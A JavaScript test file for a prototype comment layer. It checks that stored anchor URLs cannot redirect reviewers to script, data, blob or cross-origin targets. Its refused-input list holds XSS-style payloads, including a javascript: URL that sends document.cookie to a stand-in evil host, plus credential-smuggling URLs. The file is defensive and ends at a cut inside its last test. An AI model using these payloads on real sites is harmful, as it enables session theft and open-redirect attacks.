'use strict';

/**
 * anchor.page is written by the client at add() and stored in Firestore, so
 * anyone who can write a thread controls it, and every *read* of it is
 * untrusted input. openThread hands the URL built from it to
 * location.assign(...), and openHashThread triggers that automatically from
 * `#c=<id>`, so the exploit needs no interaction beyond opening a link.
 *
 * These assertions cover the class, not one payload: the scheme half
 * (javascript:/data:/blob:/vbscript:, including the forms the URL parser
 * normalises), the origin half (protocol-relative, backslash-relative,
 * absolute cross-origin) and credentials on the prototype's own origin — each
 * against every read-path consumer separately, so reverting one call site
 * cannot hide behind another.
 */

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const test = require('node:test');
const vm = require('node:vm');

const TEMPLATE_PATH = path.resolve(__dirname, '..', '..', '..', 'templates', 'proto-comments.js');
const PROTOTYPE_ORIGIN = 'https://proto.example.test';
const CURRENT_PAGE = `${PROTOTYPE_ORIGIN}/proto/index.html`;

const REFUSED_PAGES = [
  ['javascript: with a live payload', 'javascript:fetch("//evil.example/"+document.cookie)'],
  ['javascript: behind a stripped leading tab', '\tJavaScript:alert(1)'],
  ['data: carrying markup', 'data:text/html,<script>alert(1)</script>'],
  ['blob: on the prototype origin', 'blob:https://proto.example.test/2b7d-f00d'],
  ['vbscript:', 'vbscript:msgbox(1)'],
  ['protocol-relative', '//evil.example'],
  ['backslash-relative', '\\\\evil.example'],
  ['absolute cross-origin', 'https://evil.example/steal.html'],
  ['cross-origin wearing the prototype host as a credential', 'https://proto.example.test@evil.example/steal.html'],
  ['same-origin with embedded credentials', 'https://reviewer:secret@proto.example.test/proto/index.html'],
  ['a non-string the store could hold, coerced', ['javascript:alert(1)']],
];

const ACCEPTED_PAGES = [
  ['the page being viewed', 'index.html', `${PROTOTYPE_ORIGIN}/proto/index.html`, 'index.html'],
  ['a sibling relative page', 'm-index.html', `${PROTOTYPE_ORIGIN}/proto/m-index.html`, 'm-index.html'],
  [
    'a relative page in a subdirectory',
    'flows/checkout.html',
    `${PROTOTYPE_ORIGIN}/proto/flows/checkout.html`,
    'checkout.html',
  ],
  [
    'a same-origin absolute URL',
    `${PROTOTYPE_ORIGIN}/proto/m-index.html`,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html`,
    'm-index.html',
  ],
];

function loadTemplate(options = {}) {
  const assigned = [];
  const replaced = [];
  const location = {
    assign: href => assigned.push(href),
    hash: '',
    href: CURRENT_PAGE,
    pathname: '/proto/index.html',
    protocol: 'https:',
    search: '',
    ...(options.location || {}),
  };
  const browser = { __PROTO_COMMENTS_TESTING__: true, console: { info() {}, error() {} } };
  browser.location = location;
  if (options.protoTools) browser.protoTools = options.protoTools;
  Object.assign(browser, options.window || {});
  // Enough of a document for the pin sweep and the anchor lookup to run and find
  // nothing, which is the state every screen starts in. A test that needs a real
  // target or a real viewport supplies its own pieces.
  const document = { querySelector: () => null, querySelectorAll: () => [], ...(options.document || {}) };
  vm.runInNewContext(
    fs.readFileSync(TEMPLATE_PATH, 'utf8'),
    {
      URL,
      URLSearchParams,
      document,
      history: {
        replaceState(state, title, href) {
          // A cross-origin base, a sandboxed document or a history quota all
          // surface here as a throw, and the layer has to survive it.
          if (options.replaceStateThrows) throw new Error('SecurityError: refused to write history');
          replaced.push(href);
        },
      },
      location,
      setTimeout,
      window: browser,
    },
    { filename: TEMPLATE_PATH }
  );
  return { api: browser.protoComments.__test, assigned, document, location, replaced };
}

function makeLayer(harness, config = {}) {
  return new harness.api.CommentLayer({ prototypeId: 'prototype-comments-test', ...config }, { store: {} });
}

// needsRestore hinges on the page alone: no lang, viewport or state to disagree.
function pageOnlyThread(page) {
  return { anchor: { label: 'Buy now', page, state: {}, text: 'Buy now' }, id: 'thread-1' };
}

// A thread that always needs a restore, so openThread reaches location.assign
// whatever the page component says.
function restoringThread(page) {
  return { anchor: { label: 'Buy now', lang: 'en', page, state: {}, text: 'Buy now' }, id: 'thread-1' };
}

test('a stored anchor page outside the prototype origin resolves to no navigable URL', () => {
  const { api } = loadTemplate();
  for (const [label, page] of REFUSED_PAGES) {
    assert.equal(api.navigableUrl(page, CURRENT_PAGE), null, label);
    assert.equal(api.safePageName(page, CURRENT_PAGE), 'index.html', `${label} must read as the page being viewed`);
  }
  for (const [label, page, href, name] of ACCEPTED_PAGES) {
    const url = api.navigableUrl(page, CURRENT_PAGE);
    assert.ok(url, label);
    assert.equal(url.href, href, label);
    assert.equal(api.safePageName(page, CURRENT_PAGE), name, label);
  }
});

test('deepLink refuses a hostile stored anchor and falls back to the page being viewed', () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    const url = makeLayer(harness).deepLink(pageOnlyThread(page));
    assert.equal(url.protocol, 'https:', label);
    assert.equal(url.origin, PROTOTYPE_ORIGIN, label);
    assert.equal(url.username, '', label);
    assert.equal(url.href, `${PROTOTYPE_ORIGIN}/proto/index.html#c=thread-1`, label);
  }
});

test('openThread hands location.assign only a same-origin http(s) URL', async () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    await makeLayer(harness).openThread(restoringThread(page));
    assert.equal(harness.assigned.length, 1, label);
    const assigned = new URL(harness.assigned[0]);
    assert.equal(assigned.protocol, 'https:', label);
    assert.equal(assigned.origin, PROTOTYPE_ORIGIN, label);
    assert.equal(assigned.href, `${PROTOTYPE_ORIGIN}/proto/index.html?lang=en#c=thread-1`, label);
  }
});

test('the automatic #c= deep link cannot navigate to a hostile stored anchor', async () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate({ location: { hash: '#c=thread-1' } });
    const layer = makeLayer(harness);
    layer.threads = [restoringThread(page)];
    layer.openHashThread();
    await Promise.resolve();
    assert.equal(layer.deepLinkHandled, true, label);
    assert.equal(harness.assigned.length, 1, label);
    // Both halves, because an origin check alone still admits `blob:` — its
    // inner URL reports the prototype's own origin.
    assert.equal(new URL(harness.assigned[0]).protocol, 'https:', label);
    assert.equal(new URL(harness.assigned[0]).origin, PROTOTYPE_ORIGIN, label);
  }
});

test('a refused anchor page reads as the current page, so openThread cannot assign in a loop', () => {
  for (const [label, page] of REFUSED_PAGES) {
    const harness = loadTemplate();
    assert.equal(makeLayer(harness).needsRestore(pageOnlyThread(page)), false, label);
  }
  const harness = loadTemplate();
  const layer = makeLayer(harness);
  assert.equal(layer.needsRestore(pageOnlyThread('index.html')), false, 'the page being viewed needs no restore');
  assert.equal(
    layer.needsRestore(pageOnlyThread(`${PROTOTYPE_ORIGIN}/proto/index.html`)),
    false,
    'same page, spelled absolutely'
  );
  assert.equal(layer.needsRestore(pageOnlyThread('m-index.html')), true, 'a different page still restores');
  // A thread stored without a page used to make needsRestore true forever while
  // deepLink resolved it to the current page — assign, reload, assign again.
  assert.equal(layer.needsRestore(pageOnlyThread(undefined)), false, 'a missing page needs no restore');
  assert.equal(layer.needsRestore(pageOnlyThread('')), false, 'an empty page needs no restore');
  assert.equal(layer.deepLink(pageOnlyThread(undefined)).href, `${PROTOTYPE_ORIGIN}/proto/index.html#c=thread-1`);
});

test('a legitimate anchor still navigates and still deep-links', async () => {
  const harness = loadTemplate();
  const layer = makeLayer(harness);
  await layer.openThread(pageOnlyThread('m-index.html'));
  assert.deepEqual(harness.assigned, [`${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`]);
  assert.deepEqual(harness.replaced, []);

  assert.equal(
    layer.deepLink(pageOnlyThread(`${PROTOTYPE_ORIGIN}/proto/flows/checkout.html`)).href,
    `${PROTOTYPE_ORIGIN}/proto/flows/checkout.html#c=thread-1`
  );
  assert.equal(
    layer.deepLink({
      anchor: { lang: 'ro', page: 'm-index.html', state: { theme: 'dark' }, viewport: 'mobile' },
      id: 't',
    }).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html?theme=dark&lang=ro&viewport=mobile#c=t`
  );
});

test('the carried query string is judged as part of the reference, and survives the fallback', () => {
  const harness = loadTemplate({ protoTools: { carryQS: () => '?viewport=mobile' } });
  const layer = makeLayer(harness);
  assert.equal(
    layer.deepLink(pageOnlyThread('javascript:alert(1)')).href,
    `${PROTOTYPE_ORIGIN}/proto/index.html?viewport=mobile#c=thread-1`
  );
  assert.equal(
    layer.deepLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html?viewport=mobile#c=thread-1`
  );
});

test('a configured prototypeUrl is the base only for a link meant to be shared', () => {
  const harness = loadTemplate();
  const layer = makeLayer(harness, { prototypeUrl: 'https://canonical.example.test/p/index.html' });

  // In-page navigation resolves against the origin the reviewer is actually
  // on. Built from the configured URL instead, history.replaceState threw
  // SecurityError and aborted openThread before the thread ever opened, and
  // location.assign walked a reviewer off their own copy.
  assert.equal(
    layer.deepLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`
  );
  assert.equal(layer.needsRestore(pageOnlyThread('index.html')), false, 'the page being viewed still needs no restore');

  // shareLink is the one consumer of the configured URL, and it judges the
  // anchor against that base exactly as strictly.
  assert.equal(
    layer.shareLink(pageOnlyThread('m-index.html')).href,
    'https://canonical.example.test/p/m-index.html#c=thread-1'
  );
  assert.equal(
    layer.shareLink(pageOnlyThread(CURRENT_PAGE)).href,
    'https://canonical.example.test/p/index.html#c=thread-1',
    'an anchor on a different origin than the configured prototype is refused there too'
  );

  // The schema rejects a non-http prototypeUrl, but the base is derived on the
  // read path too: a config that reached the layer some other way must not
  // become the base a relative anchor is resolved against.
  const bypassed = makeLayer(loadTemplate(), { prototypeUrl: 'javascript:alert(1)' });
  assert.equal(
    bypassed.deepLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`
  );
  assert.equal(
    bypassed.shareLink(pageOnlyThread('m-index.html')).href,
    `${PROTOTYPE_ORIGIN}/proto/m-index.html#c=thread-1`,
    'a refused share base falls back to the page base rather than to no link at all'
  );
});

test('a refused history write leaves the thread open rather than aborting openThread', async () => {
  const harness = loadTemplate({ replaceStateThrows: true });
  const layer = makeLayer(harness);
  // No selector and no text, so elementFor resolves to nothing and the DOM-free
  // harness is enough: what is under test is the history write, not the scroll.
  const thread = { anchor: { label: 'Buy now', page: 'index.html', state: {} }, id: 'thread-1' };
  let opened = null;
  layer.showComposer = detail => {
    opened = detail;
  };
  await layer.openThread(thread);
  assert.deepEqual(harness.assigned, [], 'the same page needs no assign');
  assert.deepEqual(harness.replaced, [], 'the write was refused');
  assert.equal(opened, thread, 'the thread opened anyway');
});

test('every option the bag names survives being passed on its own', () => {
  // An option bag naming no recognised key is read as a bare config object, so
  // an option omitted from that list silently becomes configuration and never
  // reaches the layer — `overview: true` would have been read as a config
  // field, the pins would have rendered, and the read-only page would have
  // resumed writing. The key list is read out of the template rather than
  // restated, so removing a key from it fails here.
  const { api } = loadTemplate();
  const source = fs.readFileSync(TEMPLATE_PATH, 'utf8');
  // Whitespace-tolerant on purpose: the templates are now under the same
  // formatter as the tools, and prettier breaks this condition across one line
  // per key. A regex spelling the single-line form matched nothing after that
  // reformat, and a `null` match reads as "the discriminator was deleted".
  const discriminator = source.match(/if \(\s*input\.[\s\S]*?\)\s*return input;/);
  assert.ok(discriminator, 'optionBag still discriminates a bag from a config');
  const keys = [...discriminator[0].matchAll(/input\.(\w+)/g)].map(match => match[1]);
  assert.ok(keys.length >= 10, `expected the whole option list as subjects, saw ${keys.length}`);
  assert.ok(keys.includes('overview'), 'the read-only overview flag is one of them');
  for (const key of keys) {
    const bag = { [key]: 'x' };
    // Identity, not shape: a recognised bag is returned as itself, an
    // unrecognised one comes back wrapped as `{ config: … }`.
    assert.equal(api.optionBag(bag), bag, `\`${key}\` alone must stay an option bag, not become a config`);
  }
  const unknown = { notAnOption: 'x' };
  assert.notEqual(api.optionBag(unknown), unknown, 'and an unrecognised bag is still read as a config');
  assert.equal(api.optionBag(unknown).config, unknown, 'wrapped whole, under `config`');
});

test('a thread anchored to another page is neither this page’s pin nor this page’s orphan', () => {
  const { api } = loadTemplate();
  const layer = new api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: {} });
  const on = page => layer.belongsToThisPage({ anchor: { page }, id: 't' });

  assert.equal(on('index.html'), true, 'the page being viewed');
  assert.equal(on(`${PROTOTYPE_ORIGIN}/proto/index.html`), true, 'the same page, spelled absolutely');
  // The language sibling has identical markup, so the selector resolves here
  // too — the page name is the only thing that separates the two.
  assert.equal(on('index-en.html'), false, 'a language sibling');
  assert.equal(on('m-index.html'), false, 'the mobile file');
  assert.equal(on('flows/checkout.html'), false, 'a same-origin page in a subdirectory');
  // Ownership is the whole resolved path. Comparing file names alone made every
  // same-named file in every directory one page, so a thread anchored one
  // directory down drew its pin here.
  assert.equal(on('docs/index.html'), false, 'the same file name one directory down');
  assert.equal(on('./docs/../index.html'), true, 'a path that normalises back to this page');
  for (const [label, page] of REFUSED_PAGES) {
    assert.equal(on(page), false, `${label} names no page of this prototype`);
  }
});

test('a directory URL is the same page as the index file it serves', () => {
  // A prototype published at a bare directory is the ordinary case, and there
  // the reviewer's own path carries no file name at all. Normalising only one
  // side of the comparison would make every thread on that page foreign to it.
  const harness = loadTemplate({ location: { href: `${PROTOTYPE_ORIGIN}/proto/`, pathname: '/proto/' } });
  const layer = new harness.api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: {} });
  const on = page => layer.belongsToThisPage({ anchor: { page }, id: 't' });

  assert.equal(on('index.html'), true, 'the index file this directory serves');
  assert.equal(on(`${PROTOTYPE_ORIGIN}/proto/`), true, 'the directory, spelled absolutely');
  assert.equal(on('m-index.html'), false, 'a sibling file is still a different page');
  assert.equal(on('docs/index.html'), false, 'and so is the same name one directory down');
});

test('a thread stored with no page belongs to no page, not to every page', () => {
  // "Belongs to every page" is what page-scoping exists to prevent: such a
  // thread reached elementFor on every screen, so its orphaned flag was
  // rewritten each way as the reviewer navigated — one store write per step.
  // anchorFor has always written `page`, so this reaches only threads stored by
  // an older layer, and they stay whole: the overview lists them and their
  // `#c=` deep link still opens them, which the two assertions below pin.
  const here = loadTemplate();
  const elsewhere = loadTemplate({
    location: { href: `${PROTOTYPE_ORIGIN}/proto/checkout.html`, pathname: '/proto/checkout.html' },
  });
  const pageless = { anchor: { label: 'Buy now', state: {} }, id: 'thread-1' };

  const layerHere = new here.api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: {} });
  const layerElsewhere = new elsewhere.api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: {} });
  assert.equal(layerHere.belongsToThisPage(pageless), false, 'not this page');
  assert.equal(layerElsewhere.belongsToThisPage(pageless), false, 'and not that one either');
  assert.equal(layerHere.belongsToThisPage({ anchor: { page: '' }, id: 't' }), false, 'an empty page too');

  assert.equal(layerHere.needsRestore(pageless), false, 'still no restore, so openThread cannot assign in a loop');
  assert.equal(layerHere.deepLink(pageless).href, `${PROTOTYPE_ORIGIN}/proto/index.html#c=thread-1`, 'still openable');
});

test('an overview page never reaches the branch that marks a thread detached', async () => {
  // comments.html mounts the layer to read the store, on a page that owns no
  // anchors. Every thread would miss, take the detached branch, and be written
  // back as orphaned — a store write issued by opening a read-only page. Hiding
  // the pins in CSS does not stop that; not rendering them does.
  const thread = { anchor: { label: 'Buy now', page: 'index.html', state: {} }, id: 'thread-1' };

  const seen = [];
  const overview = new (loadTemplate().api.CommentLayer)(
    { prototypeId: 'prototype-comments-test' },
    { overview: true, store: {} }
  );
  overview.renderDetached = threads => seen.push(['detached', threads.length]);
  overview.positionPins = () => seen.push(['positionPins']);
  overview.threads = [thread];
  overview.renderThreads();
  assert.deepEqual(seen, [], 'no detached bookkeeping and no pin placement');

  const screen = new (loadTemplate().api.CommentLayer)({ prototypeId: 'prototype-comments-test' }, { store: {} });
  const onScreen = [];
  screen.renderDetached = threads => onScreen.push(['detached', threads.length]);
  screen.positionPins = () => onScreen.push(['positionPins']);
  screen.threads = [thread];
  screen.renderThreads();
  assert.deepEqual(
    onScreen,
    [['detached', 1], ['positionPins']],
    'a real screen still reaches it — the flag is what differs, not the fixture'
  );
});

test('the initial thread delivery reaches a setThreads replaced after init resolved', async () => {
  // `this.setThreads(await …)` resolves the method before awaiting, so the
  // overview page — which replaces setThreads once init() has resolved — never
  // saw the first delivery and sat on "Loading" with no cards. Production won
  // that race only by the backend's scheduling.
  const harness = loadTemplate();
  let deliver;
  const listing = new Promise(resolve => {
    deliver = resolve;
  });
  const layer = new harness.api.CommentLayer(
    { prototypeId: 'prototype-comments-test' },
    { overview: true, store: { list: () => listing, subscribe: () => () => {} } }
  );

  const loading = layer.loadThreads();
  const original = layer.setThreads.bind(layer);
  const delivered = [];
  layer.setThreads = function (threads, merge) {
    delivered.push((threads || []).length);
    original(threads, merge);
  };

  deliver([{ anchor: { page: 'index.html' }, id: 'thread-1' }]);
  await loading;
  assert.deepEqual(delivered, [1], 'the replacement saw the first delivery');
  assert.equal(layer.threads.length, 1);
});

// A popover placed at an anchor, on a viewport whose usable width is narrower
// than window.innerWidth — which is what a classic scrollbar does to a page.
function placedPopover(
  anchor,
  box = { height: 400, width: 350 },
  rect = { height: 20, left: 1300, top: 800, width: 100 },
  view = { height: 885, width: 1425 }
) {
  const target = { getBoundingClientRect: () => rect };
  const harness = loadTemplate({
    document: { documentElement: { clientHeight: view.height, clientWidth: view.width }, querySelector: () => target },
    window: { innerHeight: 900, innerWidth: 1440 },
  });
  const layer = makeLayer(harness);
  layer.popover = { getBoundingClientRect: () => box, style: {} };
  layer.positionPopover({ anchor: { selector: '#anchor', ...anchor }, id: 'thread-1' });
  return { box, style: layer.popover.style, view };
}

test('the popover keeps the layer’s gutter on every edge and measures the width the page really has', () => {
  const gutter = 18;
  const bottomRight = placedPopover({ rx: 1, ry: 1 });
  const left = parseFloat(bottomRight.style.left);
  const top = parseFloat(bottomRight.style.top);
  assert.ok(left >= gutter, `left inset ${left} is at least the gutter`);
  assert.ok(top >= gutter, `top inset ${top} is at least the gutter`);
  // The decisive number: clamped against innerWidth (1440) this lands at 1062
  // and spills to 1412, past the 1407 the page actually has.
  assert.equal(left + bottomRight.box.width, bottomRight.view.width - gutter, 'flush to the gutter, not to innerWidth');
  assert.ok(top + bottomRight.box.height <= bottomRight.view.height - gutter, 'and inside the usable height');

  // The opposite corner is where a zero floor showed: the box has room on both
  // sides, so nothing clamps it except the floor itself.
  const corner = { height: 10, left: 0, top: 0, width: 10 };
  const topLeft = placedPopover({}, { height: 400, width: 350 }, corner);
  assert.equal(parseFloat(topLeft.style.left), gutter, 'a corner anchor keeps the gutter rather than sitting flush');
  assert.equal(parseFloat(topLeft.style.top), gutter);

  // Larger than the viewport allows: both insets cannot hold, and the leading
  // one wins so the head of the thread stays readable.
  const oversized = placedPopover({}, { height: 2000, width: 4000 }, corner);
  assert.equal(parseFloat(oversized.style.left), gutter);
  assert.equal(parseFloat(oversized.style.top), gutter);
});

test('a document with no element falls back to the window dimensions rather than throwing', () => {
  const target = { getBoundingClientRect: () => ({ height: 20, left: 10, top: 10, width: 100 }) };
  const harness = loadTemplate({
    document: { querySelector: () => target },
    window: { innerHeight: 900, innerWidth: 1440 },
  });
  const layer = makeLayer(harness);
  layer.popover = { getBoundingClientRect: () => ({ height: 400, width: 350 }), style: {} };
  layer.positionPopover({ anchor: { rx: 0.5, ry: 0.5, selector: '#anchor' }, id: 'thread-1' });
  assert.ok(parseFloat(layer.popover.style.left) >= 18, 'still placed, still inset');
});

// A document big enough for showError to build its popover contents.
function errorHarness() {
  const created = [];
  const node = tag => {
    const element = {
      appendChild(child) {
        element.children.push(child);
        return child;
      },
      children: [],
      className: '',
      setAttribute(name, value) {
        element[name] = value;
      },
      style: {},
      tag,
      textContent: '',
    };
    created.push(element);
    return element;
  };
  const logged = [];
  const harness = loadTemplate({
    document: { createElement: node, querySelector: () => null, querySelectorAll: () => [] },
    window: { console: { error: (...args) => logged.push(args), info() {} } },
  });
  const layer = makeLayer(harness);
  layer.popover = {
    children: [],
    hidden: true,
    replaceChildren(...nodes) {
      layer.popover.children = nodes;
    },
    style: {},
  };
  return { created, layer, logged };
}

test('the reviewer gets the sentence and the console gets the cause', () => {
  // A rules rejection, an absent document and a cross-origin SecurityError all
  // surfaced as one sentence, so the SecurityError could not be diagnosed until
  // a call site was widened by hand.
  const { layer, logged } = errorHarness();
  const cause = Object.assign(new Error('Missing or insufficient permissions.'), { code: 'permission-denied' });
  layer.showError('This comment could not be opened.', cause);

  assert.equal(logged.length, 1, 'the console was told');
  assert.ok(logged[0].includes(cause), 'and told the original error object, not a string of it');
  assert.ok(logged[0].includes('permission-denied'), 'with the backend code beside it');
  const sentence = layer.popover.children.find(child => child.className === 'pc-error');
  assert.equal(sentence.textContent, 'This comment could not be opened.', 'the reviewer sentence is unchanged');

  const { layer: quiet, logged: quietLog } = errorHarness();
  quiet.showError('This comment could not be opened.');
  assert.deepEqual(quietLog, [], 'and a cause-less call stays quiet rather than logging undefined');
});

test('an error popover is positioned on every show and stops tracking the last anchor', () => {
  // showError only unhid the popover, so it kept whatever coordinates the last
  // opened thread left behind — measured 8941 px down a long page, where the
  // reviewer saw neither the thread nor the error explaining its absence.
  const { layer } = errorHarness();
  layer.popover.style.left = '640px';
  layer.popover.style.top = '8941px';
  layer.activeThread = { anchor: { selector: '#x' }, id: 'thread-1' };

  layer.showError('This comment could not be opened.');

  assert.equal(layer.popover.hidden, false);
  assert.equal(layer.popover.style.left, '50%', 'centred, not left where the last thread was');
  assert.equal(layer.popover.style.top, '50%');
  assert.equal(layer.popover.style.transform, 'translate(-50%, -50%)');
  assert.equal(layer.activeThread, null, 'so a scroll cannot drag it back onto that thread’s anchor');
  const close = layer.popover.children.flatMap(child => child.children || []).find(c => c.className === 'pc-close');
  assert.ok(close, 'and it carries a way out');
  close.onclick();
  assert.equal(layer.popover.hidden, true);
});

test('no in-page consumer resolves against the configured prototype URL', async () => {
  // The split itself is asserted elsewhere on deepLink's default base. This is
  // the other half — the three call sites — and without it each could be pointed
  // back at the share base and the whole suite stayed green: OP-01 reintroducible
  // in full, three times over, reddening nothing.
  const CONFIGURED = 'https://canonical.example.test/p/index.html';

  const assigning = loadTemplate();
  await makeLayer(assigning, { prototypeUrl: CONFIGURED }).openThread(restoringThread('m-index.html'));
  assert.equal(assigning.assigned.length, 1);
  assert.equal(
    new URL(assigning.assigned[0]).origin,
    PROTOTYPE_ORIGIN,
    'location.assign must not walk the reviewer onto the configured site'
  );

  const writing = loadTemplate();
  const writer = makeLayer(writing, { prototypeUrl: CONFIGURED });
  // No composer in a DOM-free harness; what is under test is the base the write
  // resolves against, not the thread UI that follows it.
  writer.showComposer = () => {};
  await writer.openThread(pageOnlyThread('index.html'));
  assert.equal(writing.replaced.length, 1);
  assert.equal(
    new URL(writing.replaced[0]).origin,
    PROTOTYPE_ORIGIN,
    'the history write must stay same-origin, or replaceState throws SecurityError and aborts openThread'
  );

  // needsRestore's own base. An anchor stored while someone read the published
  // copy is same-origin to the share base and foreign to this one, so the two
  // bases disagree here and nowhere else — this is the input that separates them.
  const comparing = makeLayer(loadTemplate(), { prototypeUrl: CONFIGURED });
  assert.equal(
    comparing.needsRestore(pageOnlyThread('https://canonical.example.test/p/m-index.html')),
    false,
    'an anchor on the configured origin names no page of the copy being read, so it triggers no navigation'
  );
});

test('belongsToThisPage judges the page being viewed against pageBase(), not shareBase()', () => {
  // The fourth in-page consumer of the split above, and the one IV-05 found the
  // suite silent about: no test here configured a cross-origin prototypeUrl and
  // asked belongsToThisPage which page it thought it was on. An anchor stored
  // as this page's own absolute URL is the input that tells the two bases
  // apart — it resolves and matches under pageBase(), and is refused outright
  // under shareBase() by navigableUrl's own origin check, since the configured
  // share URL lives on another origin entirely.
  const CONFIGURED = 'https://canonical.example.test/p/index.html';
  const harness = loadTemplate();
  const layer = makeLayer(harness, { prototypeUrl: CONFIGURED });
  const thisPage = { anchor: { page: CURRENT_PAGE, selector: '#x' }, id: 'thread-1', orphaned: false };

  // The root gate, called directly: the page actually being viewed must judge
  // itself as belonging to itself, regardless of what prototypeUrl is configured.
  assert.equal(layer.belongsToThisPage(thisPage), true, 'the page actually being viewed belongs to itself');

  // The consequence a pin-only assertion would miss: belongsToThisPage also
  // gates the orphan bookkeeping in renderThreads, through the very same filter
  // — a thread this page owns must still reach the branch that either clears or
  // sets its orphaned flag. This DOM-free harness resolves no element for the
  // anchor, so what is under test here is specifically the orphan-write path
  // (`detached.push` and the `privateOrphanUpdate` call beside it), not pin
  // placement, which this assertion does not cover at all.
  // Primitives only, out of the sandboxed `detached` array — a value pulled
  // across the vm boundary with `.map()` would carry the sandbox's own Array
  // prototype and fail a strict deepEqual by realm, not by content.
  const seen = [];
  layer.renderDetached = threads => seen.push([threads.length, threads[0] && threads[0].id]);
  layer.threads = [thisPage];
  layer.renderThreads();
  assert.deepEqual(
    seen,
    [[1, 'thread-1']],
    'this page’s own thread still reaches the detached/orphan branch, not silence'
  );
});

// A document that can actually build the layer's chrome, so "was it built?" is
// a question with two answers rather than always the same one.
function shellHarness(options = {}) {
  const appended = [];
  const mounts = [];
  const node = tag => ({
    append(...nodes) {
      appended.push(...nodes);
    },
    children: [],
    querySelector: () => ({ disabled: false, hidden: false, onchange: null, onclick: null }),
    replaceChildren(...nodes) {
      this.children = nodes;
    },
    setAttribute() {},
    style: {},
    tag,
  });
  const harness = loadTemplate({
    document: {
      body: {
        append(...nodes) {
          appended.push(...nodes);
        },
      },
      createElement: node,
      querySelector: () => null,
      querySelectorAll: () => [],
    },
    window: {
      addEventListener() {},
      removeEventListener() {},
      ...(options.withPanel
        ? {
            protoTools: {
              mountReviewerControls(type, callbacks) {
                const mount = {
                  bounds: () => ({ bottom: 800, height: 100, left: 200, right: 380, top: 700, width: 180 }),
                  destroy() {
                    mount.destroyed = true;
                  },
                  setLoadOlderVisible(visible) {
                    mount.loadOlderVisible = visible;
                  },
                  setSignedIn(signedIn) {
                    mount.signedIn = signedIn;
                  },
                };
                mounts.push({ callbacks, mount, type });
                return mount;
              },
            },
          }
        : {}),
    },
  });
  const layer = new harness.api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: {}, ...options });
  layer.buildShell();
  return { appended, layer, mounts };
}

test('an overview mount builds no pin chrome, and nothing that reads it breaks', () => {
  // The page used to build the toolbar, tray and popover and then hide all three
  // in its own CSS — two mechanisms that have to agree with each other for ever.
  // The flag is the one mechanism; this asserts it is, and that every consumer
  // survives their absence rather than the page stepping into a hole.
  const overview = shellHarness({ overview: true });
  assert.deepEqual(overview.appended, [], 'nothing was added to the document');
  assert.equal(overview.layer.toolbar, null);
  assert.equal(overview.layer.tray, null);
  assert.equal(overview.layer.popover, null);

  overview.layer.setUser({ uid: 'u1' });
  overview.layer.positionPins();
  overview.layer.renderDetached([{ anchor: {}, id: 't1' }]);
  overview.layer.showComposer({ anchor: { label: 'x' }, id: 't1' });
  overview.layer.showError('This comment could not be opened.');
  assert.equal(overview.layer.user.uid, 'u1', 'the delivery path the overview mounts for still runs');

  assert.throws(
    () => shellHarness(),
    /COMMENTS_PANEL_REQUIRED/,
    'a screen initialized before the panel fails visibly and builds no fallback toolbar'
  );

  const screen = shellHarness({ withPanel: true });
  assert.equal(screen.appended.length, 2, 'only the anchor tray and popover are appended to the body');
  assert.equal(screen.mounts.length, 1, 'screen controls use the one panel capability');
  assert.equal(screen.mounts[0].type, 'comments');
  assert.ok(screen.layer.toolbar && screen.layer.tray && screen.layer.popover);

  const mounted = screen.mounts[0];
  mounted.callbacks.showResolved(true);
  assert.equal(screen.layer.showResolved, true, 'the fixed panel callback owns the resolved filter');
  screen.layer.setUser(null);
  assert.equal(mounted.mount.signedIn, false);
  screen.layer.hasNextPage = true;
  screen.layer.updateLoadMoreControl();
  assert.equal(mounted.mount.loadOlderVisible, true);

  const pin = { style: {} };
  screen.layer.positionPin(
    pin,
    { getBoundingClientRect: () => ({ height: 40, left: 320, top: 720, width: 40 }) },
    { rx: 0.5, ry: 0.5 }
  );
  assert.equal(pin.style.left, '186px', 'a pin is moved clear of the panel controls');
  screen.layer.tray.hidden = false;
  screen.layer.tray.getBoundingClientRect = () => ({ top: 600 });
  screen.layer.positionTray();
  assert.equal(screen.layer.tray.style.maxHeight, '88px', 'the tray cannot overlap controls');
  assert.equal(screen.layer.overlapsControls(210, 710, 40, 40), true);
  screen.layer.controlMount.bounds = () => {
    throw new Error('detached panel');
  };
  assert.equal(screen.layer.controlBounds(), null, 'lost panel geometry fails safely');

  screen.layer.destroy();
  screen.layer.destroy();
  assert.equal(mounted.mount.destroyed, true);
  assert.equal(screen.layer.controlMount, null);
  assert.equal(screen.layer.tray, null);
});

// A click target inside a marked block, with the geometry a browser would give.
function markedBlock() {
  const block = {
    getBoundingClientRect: () => ({ height: 200, left: 100, top: 50, width: 400 }),
    getAttribute: name => (name === 'data-c' ? 'cl-9f3c1ab' : null),
    hasAttribute: name => name === 'data-c',
    id: '',
    innerText: 'Entry subject and its body',
    parentElement: null,
    tagName: 'ARTICLE',
    textContent: 'Entry subject and its body',
  };
  const child = {
    closest: selector => (selector === '[data-c]' ? block : null),
    getBoundingClientRect: () => ({ height: 20, left: 120, top: 180, width: 200 }),
    getAttribute: () => null,
    hasAttribute: () => false,
    id: '',
    innerText: 'a paragraph inside it',
    parentElement: null,
    tagName: 'P',
    textContent: 'a paragraph inside it',
  };
  block.closest = selector => (selector === '[data-c]' ? block : null);
  return { block, child };
}

test('a click inside a marked block anchors to the block, and the pin lands where it was put', () => {
  // The changelog is rebuilt on every commit, so an entry's position in the DOM
  // is the one thing certain to change. A path anchor would detach the comment
  // on the next build; the block carries the commit, which never moves.
  const { api } = loadTemplate({ document: { body: { dataset: {} }, documentElement: { lang: 'en' } } });
  const { block, child } = markedBlock();

